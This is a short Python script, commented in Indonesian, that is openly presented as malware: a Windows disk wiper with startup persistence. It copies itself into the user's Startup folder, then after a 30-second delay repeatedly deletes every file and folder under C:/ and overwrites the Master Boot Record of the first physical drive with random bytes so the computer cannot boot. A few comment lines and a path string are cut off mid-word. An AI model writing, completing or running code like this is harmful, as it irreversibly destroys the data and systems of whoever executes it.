import os
import time
import shutil
import threading

def destroy_system():
    time.sleep(30)  # Tunggu 30 detik sebelum ngerusak
    while True:
        try:
            # Hapus semua file di direktori utama
            for root, dirs, files in os.walk("C:/"):
                for file in files:
                    try:
                        os.remove(os.path.join(root, file))
                    except:
                        pass
                for dir in dirs:
                    try:
                        shutil.rmtree(os.path.join(root, dir))
                    except:
                        pass
            # Overwrite MBR (Master Boot Record) untuk bikin komputer gak bisa bo
            with open("\\\\.\\PhysicalDrive0", "wb") as mbr:
                mbr.write(os.urandom(512))
        except:
            pass

def persist():
    # Tambahkan malware ke startup agar tetap berjalan meskipun komputer dimatiin
    startup_path = os.path.join(os.getenv('APPDATA'), 'Microsoft', 'Windows', 'St
    malware_path = os.path.join(startup_path, 'malware.py')
    shutil.copyfile(__file__, malware_path)

if __name__ == "__main__":
    persist()
    threading.Thread(target=destroy_system).start()
